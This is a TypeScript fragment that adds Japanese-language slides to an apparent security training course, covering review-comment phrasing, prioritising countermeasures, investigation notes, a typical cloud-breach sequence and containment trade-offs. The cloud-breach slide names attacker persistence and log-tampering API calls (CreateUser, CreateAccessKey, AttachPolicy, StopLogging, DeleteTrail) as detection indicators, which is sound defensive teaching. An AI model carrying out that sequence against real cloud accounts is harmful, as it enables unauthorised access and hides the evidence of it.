        ],
      },
    ],
  },
  s22: {
    add: [
      {
        after: "コード比較：コンテナの起動設定",
        slides: [
          concept(
            "レビュー指摘の言語化：「ダメです」で終わらせない",
            [
              "指摘：何が、どの行で、起きうるか（事実）",
              "根拠：なぜ危険か、どんな条件で成立するか（理由）",
              "提案：どう直すか、代替案と、直さない場合のリスク",
            ],
            [
              P("弱い指摘", "「Resource に * は危ないです」", "理由も直し方も無い", "danger"),
              P("伝わる指摘", "「L12 の s3:* は、この Lambda が不要な削除権限も持つため、キー漏えい時に全データを消される。s3:GetObject を arn:…/reports/* に絞ってください」", "事実・理由・提案が揃っている", "safe"),
              P("合意の取り方", "「今回は開発環境のみ。本番前に絞る」と、期限を残す", "直さない判断も、記録する", "neutral"),
            ],
            "レビューは、相手を責める場ではなく、リスクを共有して判断する場です。「事実 → 根拠 → 提案」の順に書くと、短くても伝わり、議論が早く終わります（CIS Benchmarks / CWE-732）。",
          ),
        ],
      },
    ],
  },
  s25: {
    add: [
      {
        after: "コード比較：設計の対策を、コードに残す",
        slides: [
          concept(
            "設計トレードオフ：対策は「全部」ではなく、優先順位で",
            [
              "リスク = 起きやすさ × 被害の大きさ。全てを同じ強さで守ると、止まる",
              "「防ぐ」「検知する」「受け入れる」を、脅威ごとに選ぶ",
              "決めた理由と、見直す時期を、設計メモに残す",
            ],
            [
              P("防ぐ", "認可・入力検証・暗号化", "被害が大きく、確実に防げるもの", "safe"),
              P("検知する", "監査ログ・アラート", "防ぎ切れない / 誤検知のコストが高いもの", "neutral"),
              P("受け入れる", "理由・期限・責任者を明記", "コストが被害を上回るもの（黙って放置しない）", "danger"),
            ],
            "STRIDE で脅威を洗い出した後に、本当に価値があるのは「何を先にやるか」の説明です。対策のコストとリスクを並べ、根拠をもって優先順位を付けましょう。",
          ),
        ],
      },
    ],
  },
  s27: {
    add: [
      {
        after: "コマンド比較：間隔の規則性を数える",
        slides: [
          concept(
            "レビュー指摘の言語化：調査メモの書き方（事実・推測・不明）",
            [
              "事実：パケットやログに、そのまま写っていること（時刻・IP・バイト数）",
              "推測：事実から言えそうなこと（ビーコン通信の可能性）。根拠を併記する",
              "不明：この証拠だけでは分からないこと（通信の中身が暗号化されている）",
            ],
            [
              P("事実", "10 秒おきに、同じ宛先へ 312 バイトの POST", "再現できる観測", "safe"),
              P("推測", "定期的に外部と通信している（C2 の可能性）", "「可能性」と書き、根拠を示す", "neutral"),
              P("不明", "中身（暗号化）/ 何が持ち出されたか", "断定しない。次の調査へつなげる", "danger"),
            ],
            "調査結果は、読む人が「どこまで確かか」を判断できる形で書きます。事実と推測を混ぜると、誤った封じ込めや、過大な報告につながります。",
          ),
        ],
      },
    ],
  },
  s28: {
    add: [
      {
        after: "調査比較：漏えいしたキーの対応",
        slides: [
          concept(
            "実インシデントの構造分析：クラウド侵害の典型的な流れ",
            [
              "入口：漏えいしたアクセスキー、公開された設定、強すぎる権限",
              "拡大：権限の確認 → 新しいユーザー・キーの作成（持続化）→ データ取得",
              "痕跡：普段と違う地域・時刻、監査ログの停止、権限変更の API",
            ],
            [
              P("1. 入口", "漏えいしたキーで API を呼ぶ", "ログ: 想定外の IP・地域", "danger"),
              P("2. 持続化", "CreateUser / CreateAccessKey / AttachPolicy", "ログ: 権限変更の API 呼び出し", "danger"),
              P("3. 隠蔽", "StopLogging / DeleteTrail", "ログ: 監査ログの停止そのものが痕跡", "danger"),
            ],
            "ある事案の細部ではなく、「入口 → 持続化 → 隠蔽」の構造で覚えると、どのクラウドでも探す場所が分かります。監査ログは、別アカウントへ転送して、改ざんされないようにします（MITRE ATT&CK Cloud）。",
          ),
        ],
      },
    ],
  },
  s29: {
    add: [
      {
        after: "文書比較：初動の報告メモ",
        slides: [
          concept(
            "設計トレードオフ：封じ込めの強さと、事業への影響",
            [
              "強い封じ込め（全面停止・全キー失効）：被害は止まるが、業務も止まる",
              "限定的な封じ込め（対象の隔離・個別失効）：影響は小さいが、取りこぼしのリスク",
              "判断者・基準・記録を、事前に決めておく（その場で議論しない）",
            ],
            [
              P("強く止める", "サービス停止 / 全キー失効", "被害拡大を最優先。業務影響が大", "danger"),
              P("限定して止める", "対象アカウント・ホストの隔離", "影響は小さい。範囲の特定が前提", "neutral"),
              P("事前の合意", "「どの条件で、誰が、どこまで止めるか」", "初動の迷いを減らす", "safe"),
            ],
            "正解は 1 つではありません。判断の根拠（確認できた事実・不確かな点）と、後で見直す時刻を記録することが、事後の振り返り（教訓）に役立ちます（NIST SP 800-61）。",
          ),
        ],
      },
    ],
  },
};
for (const [k, v] of Object.entries(EXTRA_C)) {
  const cur = EXTRA[k];
  EXTRA[k] = cur ? { drop: [...(cur.drop ?? []), ...(v.drop ?? [])], add: [...(cur.add ?? []), ...(v.add ?? [])] } : v;
}

export function applyExtras(id: string, slides: StudySlide[] | undefined): StudySlide[] | undefined {
  const edit = EXTRA[id];
  if (!slides || !edit) return slides;
  let out = slides.filter((s) => !(edit.drop ?? []).some((d) => "title" in s && s.title.includes(d)));
  for (const a of edit.add ?? []) {
    const i = out.findIndex((s) => "title" in s && s.title.includes(a.after));
    if (i < 0) throw new Error(`extras: anchor not found in ${id}: ${a.after}`);
    const section = out[i].section;
    out = [...out.slice(0, i + 1), ...a.slides.map((s) => ({ ...s, section }) as StudySlide), ...out.slice(i + 1)];
  }
  return out;
}
